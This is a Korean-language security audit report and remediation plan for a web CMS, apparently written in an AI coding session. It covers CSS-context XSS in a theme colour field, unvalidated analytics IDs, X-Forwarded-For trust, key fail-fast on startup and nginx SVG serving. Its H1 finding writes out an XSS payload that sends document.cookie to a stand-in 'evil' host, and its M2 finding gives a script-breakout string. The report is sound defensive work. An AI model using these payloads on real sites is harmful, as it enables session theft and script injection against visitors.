# 보안 감사 보고서 & 수정 계획 (2026-06-18)

> 4개 도메인(인증/인가·인젝션/살균·업로드/순회·프론트/인프라) opus 보안 에이전트 병렬 감사 + 코드 증거 기반 검증 결과.
> 이 문서는 세션 재시작 후 작업을 이어가기 위한 SSOT(핸드오프) 문서다.

## ✅ 구현 완료 (2026-06-18)

**진행 결정된 6건(H1·H3·M2·M3·M4·M5) 전부 구현·검증 완료.** M1·H2는 합의대로 제외(별도 단계적 작업).

- **⚑ 2값 확정**: ① accent 저장 형식 = `oklch(...)`(프리셋·ACCENTS 팔레트·시드 `oklch(0.70 0.15 60)`·카테고리색) **또는** `#rrggbb`(네이티브 `<input type=color>`) → 정규식 두 형식 모두 수용. ② 커스텀 파비콘 = `uploadImage(usage:"cover_og")`로 webp/avif 재인코딩 → `.ico`/`.svg`로 서빙 안 됨 → nginx svg/ico 403 안전.
- **변경 파일**: backend `ThemeAdminService`(H1 COLOR 검증 accent+catColors)·`SettingsAdminService`(M2 GA4/CLARITY 검증+저장 trim 정규화)·`RateLimitFilter`(M3 XFF 신뢰프록시 게이트)·`JwtKeyProvider`·`OtpCrypto`(H3 Environment 주입 fail-fast) / frontend `theme.ts`(tokensToCss `[<>{}\;]` 제거)·`AnalyticsScripts.tsx`(inline `<` escape)·`HeadInjection.tsx`(M5 http-equiv 제거) / `deploy/nginx/wow-infos.conf`(M4 svg/ico 403).
- **M3 회귀 1건 발견·수정**: 통합테스트가 `bindToApplicationContext`+XFF로 per-IP rate-limit 격리를 시뮬레이션하는데 mock 커넥터는 remoteAddress=null. "loopback일 때만 신뢰"가 null을 거부해 5건 실패 → "**null(식별 불가) 또는 loopback이면 신뢰**"로 수정(Reactor Netty는 실연결에서 remote non-null이라 prod 안전). 전체 green.
- **테스트 추가**: `ThemeAdminServiceValidationTest`(신규, accent/catColors 긍정+악성), `TokenServiceTest`·`OtpServiceTest`(prod fail-fast), `SettingsAdminIntegrationTest`(analytics 악성값 422). `validate()` 패키지-프라이빗화.
- **검증**: 백엔드 전체 test green(`SPRING_PROFILES_ACTIVE=test ./gradlew test --no-daemon`) · 프론트 `npm run build` green · 독립 security-reviewer(LOW·0 blocking·6건 모두 유효) + code-reviewer(APPROVE·0 blocker/high) 패스. code-review MEDIUM 2건 중 "저장 trim 정규화" 반영.
- **남은 작업**: ⚠️ **미커밋**(작업트리). 커밋/PR은 요청 시. 실배포 후 수동 스모크(테마 저장·분석 설정·로그인/OTP·공개 파비콘/이미지)는 운영자 몫. **M1(CSP enforce)·H2(raw script 검증)는 여전히 미적용 잔여 위험** — SUPER_ADMIN 신뢰 한 겹.

---

## 총평
- **무인증 외부 공격자 기준 Critical 0건.** 핵심 인증 파이프라인(RS256·refresh 회전·CSRF·계정잠금)·업로드/순회/SQL 방어는 평균 이상으로 견고.
- 실질 위험은 **"SUPER_ADMIN이 넣은 값이 검증 없이 모든 방문자 브라우저에서 실행"되는 stored XSS 계열** + **보상통제(CSP) 미적용**에 집중.
- 두 개 에이전트가 독립적으로 동일 결론(CSP가 `Report-Only`라 stored XSS를 못 막음)에 도달 → 교차검증됨.

| 심각도 | 건수 |
|--------|------|
| 🔴 Critical | 0 |
| 🟠 High | 3 (H1·H2·H3) |
| 🟡 Medium | 5 (M1~M5) |
| 🟢 Low/Info | 다수 (대부분 "확인 결과 안전") |

---

## 진행 결정 (2026-06-18, 사용자 합의)

| 항목 | 결정 | 비고 |
|---|---|---|
| **H1** accent 검증 | ✅ 진행 | 회귀 위험 낮음(조건부) |
| **H3** 키 fail-fast | ✅ 진행 | 로컬 프로파일 우회 주의 |
| **M2** analytics 검증 | ✅ 진행 | 거의 무위험 |
| **M3** XFF 신뢰 | ✅ 진행 | 정상 사용자 무영향 |
| **M4** nginx svg 차단 | ✅ 진행 | favicon(.ico) 경로 확인 후 |
| **M5** http-equiv 정렬 | ✅ 진행 | 무위험 |
| **M1** CSP enforce | ❌ **제외** | 회귀 위험 높음(테마 인라인·광고·임베드·Next 하이드레이션). 별도 단계적 작업으로 보류 |
| **H2** AdSense 입력 변경 | ❌ **제외** | 동작 변경 + CSP(M1)와 결합되어야 의미. 보류 |

> ⚠️ M1·H2 제외로 인해, **H1·M2는 "CSP라는 2차 방어선 없이 입력검증만으로 막는다"** 는 점을 인지할 것. 즉 입력검증이 1차이자 사실상 유일한 방어선이므로 정규식을 견고하게.

---

## ⚑ 구현 전 반드시 확인할 값 2곳 (현재 파일읽기 버그로 미확인)

1. **accent 실제 저장 형식** — `frontend/lib/theme.ts` `buildTokens`/`deriveTheme`에서 `cfg.accent`가 `--accent`로 들어가는 형식.
   - 컬러피커가 `#rrggbb`(6-hex)를 내보내는지, 아니면 hue→`oklch(...)` 파생값이 저장되는지 확인.
   - **시드 기본 accent 값**(`backend/.../db/migration/V2__seed.sql` 또는 V1)과 **모든 프리셋 accent**도 정규식을 통과해야 함.
2. **커스텀 파비콘(.ico) 서빙 경로** — M9 화이트라벨 동적 파비콘이 `/uploads/`로 `.ico` 확장자 서빙되는지.
   - 그렇다면 M4에서 `.ico`를 403으로 막으면 안 됨. (업로드가 png/webp로 변환되면 무관.)

---

## 항목별 상세

### 🟠 H1 — 테마 `accent` 값 검증 없이 공개 `<style>` 주입 → CSS 컨텍스트 탈출 XSS
- **위치**: `ThemeAdminService.java:160-169`(검증 누락) → `frontend/lib/theme.ts:135`(`tokensToCss`, 이스케이프 0) → `ThemeStyle.tsx:14`(`dangerouslySetInnerHTML`)
- **증거**: `validate()`가 `preset/radius/tone/font/mode`는 enum 검증하나 `accent`는 free-form String 그대로 저장. `tokensToCss`는 `` `${k}:${v}` `` 순수 결합.
- **악용**: accent에 `red}</style><script>fetch('//evil/'+document.cookie)</script><style>` → 모든 공개 페이지에서 실행. (raw `<style>`라 React 자동 이스케이프 미적용)
- **수정안 (두 겹)**:
  1. 백엔드 `ThemeAdminService.validate()`에 색상 정규식 검증 추가:
     ```java
     // ⚑ 실제 accent 형식 확인 후 정규식 확정 (아래는 예시 — hex+oklch+rgb+키워드 포괄)
     private static final Pattern COLOR = Pattern.compile(
         "^(#[0-9a-fA-F]{3,8}|oklch\\([0-9.%\\s/]+\\)|rgba?\\([0-9.,%\\s/]+\\)|[a-zA-Z]{1,20})$");
     private void requireColor(String value, String field) {
         if (value != null && !value.isBlank() && !COLOR.matcher(value.trim()).matches())
             throw fail(field, "허용되지 않은 색상 값입니다.");
     }
     // validate()에서: requireColor(req.accent(), "accent");
     ```
  2. 프론트 `tokensToCss` 심층방어(정상 색엔 무영향):
     ```ts
     .map(([k, v]) => `${k}:${String(v).replace(/[<>{}\\;]/g, "")}`)
     ```
- **회귀 위험**: 🟡 낮음(조건부). **정규식이 기존/프리셋/시드 accent 형식을 거부하면 테마 저장 실패.**
- **영향 화면**: **관리자 → 테마 스튜디오의 테마 저장** (사실상 유일). 같은 PUT /api/admin/theme를 타는 3액션 모두 통과해야 함: ① 색 선택/저장 ② 프리셋 적용 ③ 기본값 리셋.
  - 공개 페이지/에디터/다른 관리자 화면: **무영향**(검증은 저장 시점만).
- **catColors**: 같은 클래스지만 React `style={{}}` 객체 렌더라 위험 낮음. 이번엔 accent만 할지, catColors까지 포함할지 선택. 포함 시 "카테고리 색 지정" 화면도 영향 범위.

### 🟠 H3 — prod에서 JWT/OTP 키 미설정 시 조용히 임시 키로 기동
- **위치**: `JwtKeyProvider.java:36-46`, `OtpCrypto.java:35-46`
- **증거**: 키 없으면 프로파일 무관하게 임시 키 생성 + 경고 로그만. 반면 `PreviewTokenService.java:64`는 비운영 프로파일이 아니면 `IllegalStateException`으로 기동 차단(올바른 패턴). → 3개 시크릿 중 1개만 prod 가드(비대칭).
- **악용**: 위조 아님(임시 키도 무작위). 운영자가 `OTP_ENC_KEY` 누락 배포 시 기존 `otp_secret` 복호화 실패(`AEADBadTagException`) → **관리자 전원 2FA 락아웃**. 또는 재시작마다 전 세션 붕괴. 경고 로그만 남고 기동은 성공해 사고를 가림.
- **수정안**: `PreviewTokenService` 패턴을 두 빈(JwtKeyProvider·OtpCrypto)에 적용:
  ```java
  // 생성자에 Environment 주입
  if (isBlank(priv) || isBlank(pub)) {
      boolean nonProd = java.util.List.of(env.getActiveProfiles()).stream()
              .anyMatch(p -> p.equals("local") || p.equals("test"));
      if (!nonProd) {
          throw new IllegalStateException(
              "app.jwt.private-key/public-key 미설정 — prod 임시 키 기동 불가. env로 주입하라.");
      }
      // local/test 한정 임시 키 생성
  }
  ```
- **회귀 위험**: 🟡 낮음(주의). **로컬 프로파일 우회가 정확해야 함** — 현재 실행 중인 로컬 백엔드는 `local` 프로파일 + 고정 OTP 키(`backend/config/application-local.yml`) 사용 중이라 무영향. 단, 프로파일 판정 오류 시 다음 재시작에 로컬이 안 뜸.
- **검증**: ① `local` 프로파일로 기동되는지 ② 테스트 프로파일(`test`)에서 통합테스트가 깨지지 않는지 확인. `@SpringBootTest` 프로파일이 `test`인지 점검.

### 🟡 M2 — GA4/Clarity 분석 ID 미검증 → inline `<script>` 탈출
- **위치**: `SettingsAdminService.java:139`(검증 0) → `AnalyticsScripts.tsx:73`(`JSON.stringify(ga4)`는 `</script>` 미이스케이프)
- **악용**: clarity 값에 `abc");</script><script>...</script><script>console.log("` → inline 블록 탈출. (src URL은 `encodeURIComponent`로 안전, inline 본문이 노출)
- **수정안**:
  - 백엔드:
    ```java
    private static final Pattern GA4 = Pattern.compile("^G-[A-Z0-9]{4,20}$");
    private static final Pattern CLARITY = Pattern.compile("^[a-z0-9]{6,20}$");
    // validateAnalytics(): ga4/clarity 비어있지 않으면 형식 검증
    ```
  - 프론트(심층방어): inline에 넣을 때 `<` → `<`.
    ```ts
    const enc = (s: string) => JSON.stringify(s).replace(/</g, "\\u003c");
    ```
- **회귀 위험**: 🟢 매우 낮음. GA4는 항상 `G-...`, Clarity는 영숫자 → 실제 ID는 거부 안 됨.
- **영향 화면**: 관리자 설정의 분석(애널리틱스) 저장. 기존 저장값이 표준 형식이면 무영향.

### 🟡 M3 — `X-Forwarded-For` 무조건 신뢰 → rate-limit/계정잠금 IP 버킷 우회
- **위치**: `RateLimitFilter.java:67-75` (`clientIp()`가 신뢰 프록시 검증 없이 헤더 맨 앞 IP 채택)
- **악용**: 매 요청 XFF 위조 → IP 버킷 매번 새로 생성 → 횟수제한 무력화. 보안로그 IP 위조.
- **완화 요소(현재)**: 운영 nginx가 XFF를 `$remote_addr`로 치환 + per-account 영속 잠금(5회→15분, IP 무관)이 별도 동작 → 단일 계정 무차별은 우회 불가. "토폴로지 의존 방어"라 백엔드 포트 노출 시 뚫림.
- **수정안**: 신뢰 프록시 화이트리스트 — 직전 홉(`getRemoteAddress()`)이 신뢰 대역(127.0.0.1/cloudflared 대역)일 때만 XFF 채택, 아니면 `remoteAddress` 사용. Spring `ForwardedHeaderTransformer` 또는 설정값 게이트.
- **회귀 위험**: 🟢 매우 낮음. 로컬엔 프록시 없어 그대로 `remoteAddress`. 정상 사용자 투명. 단, 신뢰대역 설정 오류 시 모두가 프록시 IP로 묶여 과도 throttle 가능 → 신뢰대역 정확히.
- **영향 화면**: 없음(백엔드 내부). 로그인/OTP rate-limit 동작만.

### 🟡 M4 — nginx가 의도적으로 뺀 SVG/ICO를 정규식이 재허용
- **위치**: `deploy/nginx/wow-infos.conf:56-69`
  - `types{}`는 svg/ico를 의도적으로 제외(주석: "image/svg+xml 서빙은 저장형 XSS 표면")
  - 그러나 `location ~* \.(jpg|jpeg|png|webp|avif|gif|svg|ico)$ { try_files $uri =404; }`가 svg|ico를 다시 허용 → 모순.
- **현실 위험**: latent. 백엔드 파이프라인이 magic-byte 검증으로 SVG를 디스크에 저장 안 함(415). `octet-stream`+`nosniff`로 대부분 다운로드됨. 핵심은 "설정 의도(차단)와 코드 불일치".
- **수정안**:
  ```nginx
  location ~* \.svg$ { return 403; }
  location ~* \.(jpg|jpeg|png|webp|avif|gif)$ { try_files $uri =404; }
  # (선택) 그 외 확장자도 명시 차단
  ```
- **회귀 위험**: 🟢 매우 낮음. **단, ⚑ 커스텀 파비콘(.ico)이 /uploads로 서빙되면 `.ico` 403이 파비콘을 깰 수 있음** → 확인 후 `.ico`는 허용 유지하거나 favicon 경로 별도 처리.
- **영향**: 공개 사이트 파비콘/업로드 이미지 서빙(운영 nginx). 로컬(LocalUploadResourceConfig)은 별개라 무영향.

### 🟡 M5 — 프론트 메타태그 파서가 백엔드보다 느슨(`http-equiv` 허용)
- **위치**: `HtmlSanitizer.java:74`(http-equiv 미허용) vs `frontend/lib/seo/HeadInjection.tsx:18,37,45`(httpEquiv 렌더)
- **현실 위험**: latent. 백엔드가 `http-equiv`를 막아 현재 도달 0. 단 2차 게이트(프론트)가 1차보다 관대 = 심층방어 원칙 위반.
- **수정안**: `HeadInjection.parseMetaAttrs`/렌더 allowlist를 백엔드와 동일하게 `name`/`property`/`content`로 정렬, `http-equiv`/`httpEquiv` 처리 제거.
  ```tsx
  const hasKey = "name" in attrs || "property" in attrs;   // http-equiv 제거
  if (!hasKey || !("content" in attrs)) return null;
  return <meta name={attrs.name}
    {...(attrs.property ? { property: attrs.property } : {})}
    content={attrs.content} />;   // httpEquiv 렌더 안 함
  ```
- **회귀 위험**: 🟢 없음. 실사용 0.
- **영향 화면**: 없음(검증 메타 주입 경로). 사이트 인증(site verification) 메타가 정상 동작하는지만 확인.

---

## 제외 항목 (나중에 별도 작업)

### 🔴 M1 — CSP `Report-Only` → enforce 전환 (보류)
- **위치**: `deploy/nginx/wow-infos.conf:43-44`
- **이유 보류**: enforce 전환은 헤더명만 바꾸면 끝이 아님. 깨질 수 있는 것:
  1. 인라인 테마 스크립트(`ThemeScript`/`AdminThemeScript`) — nonce 없이 차단 → 테마 깜빡임/미적용
  2. **Next 16 하이드레이션 인라인 스크립트** — nonce 배선 안 하면 인터랙션 깨짐
  3. AdSense 추가 도메인(`googleads.g.doubleclick.net` 등) allowlist 누락 시 광고 안 뜸
  4. YouTube/Vimeo 임베드 frame-src 정합
- **올바른 절차**: nonce 배선 → Report-Only 위반 관찰 → 출처 보정 → 실사이트 스모크(테마/광고/임베드/하이드레이션) → enforce 전환. **H1·H2·M2를 한꺼번에 완화하는 최고 레버리지지만 가장 신중해야 함.**

### 🟠 H2 — head/body/adsense 임의 스크립트 검증 (보류)
- **위치**: `SettingsAdminService.java:142-150` → `RawHtmlInjection.tsx:21-53`(script 재생성해 실행)
- **이유 보류**: AdSense/GA 삽입은 정당한 제품 기능. "전체 스니펫 → publisher ID만"으로 바꾸면 동작 변경 + 기존 저장 스니펫 무효화. 진짜 보상통제는 M1(CSP)이라 함께 가야 의미. M1과 묶어 후속 처리.
- **현 상태 위험 인지**: 이 필드들은 검증·CSP 둘 다 없이 SUPER_ADMIN 신뢰 한 겹에만 의존. 운영상 "광고코드 변경 감사로그" 정도는 별도 고려 가능.

---

## 권장 구현 순서
1. **무위험 묶음 먼저**: M5(http-equiv) · M3(XFF) · M2(analytics) — 회귀 거의 0.
2. **M4(nginx svg)**: ⚑ favicon(.ico) 경로 확인 후 `.svg`만 차단(`.ico`는 확인 결과 따라).
3. **H3(키 fail-fast)**: 로컬/test 프로파일 우회 정확히 → 현재 로컬·테스트 무영향 확인.
4. **H1(accent 검증)**: ⚑ accent 실제 형식 확인 → 정규식 확정 → 테마 스튜디오 3액션(선택/프리셋/리셋) 스모크.
5. (보류) M1·H2는 별도 작업으로.

## 검증 전략
- 백엔드: `cd backend && SPRING_PROFILES_ACTIVE=test ./gradlew test` (현재 313~318 테스트 + 살균 34). H1/M2/H3에 검증 케이스 추가 → 회귀를 테스트가 잡게.
- 프론트: `cd frontend && npm run build` (tsc + 빌드 green).
- 수동 스모크: 테마 스튜디오 저장(H1), 분석 설정 저장(M2), 로그인/OTP(H3·M3), 공개 파비콘·이미지(M4).
- 권장: 독립 verifier + code-reviewer 패스(authoring과 review 분리 — CLAUDE.md 원칙).

## 안전 확인된 항목 (참고 — 손대지 말 것)
JWT alg=none/HS confusion 차단 · refresh 해시저장+회전+재사용탐지 · OTP replay 방지 · 계정열거 방지 · 마지막 SUPER_ADMIN 락아웃 가드 · 비번변경 시 현재비번 검증 · CSRF double-submit 상수시간 비교 · 쿠키 HttpOnly+Secure+SameSite · avifenc `ProcessBuilder(List)` argv(셸 인젝션 불가) · 업로드 magic-byte 검증 · 경로순회 `resolveSafe` 재검증 · GC symlink 미추종 · R2DBC 전부 bound 파라미터+LIKE escape · 본문 살균(Jsoup 1차 + DOMPurify 2차 + ProseBody 전 경로) · {{토큰}} `Entities.escape` · RSS CDATA · JSON-LD `\u00xx` · 시크릿 하드코딩 0(git 히스토리 클린) · CORS local 전용 · 컨테이너 non-root · DB 포트 127.0.0.1 바인딩.

## Low/Info (당장 불필요, 기록만)
- revalidate 시크릿 비상수시간 비교(`revalidate/route.ts:31`) — 내부망 전용. `timingSafeEqual` 권장.
- swagger/api-docs `permitAll` — prod에서 `springdoc.api-docs.enabled=false` 권장.
- `/uploads/**` 무인증 — 미발행 글 cover가 128bit UUID URL로 접근 가능(열거 불가). 공개 블로그라 대체로 수용.
- 인메모리 상태(otp_pending 소각·replay·rate-limit) — 현재 단일 인스턴스 가정과 정합. 수평 확장 시 Redis 필요.
- `poweredByHeader` 미비활성 → `X-Powered-By` 노출(경미). `next.config`에 `poweredByHeader: false`.

---
_생성: 2026-06-18 / Claude Code 보안 감사 세션. 파일읽기 OS 권한 버그로 세션 재시작 예정 — 재개 시 이 문서 기준으로 ⚑ 2값 먼저 확인 후 위 순서대로 진행._
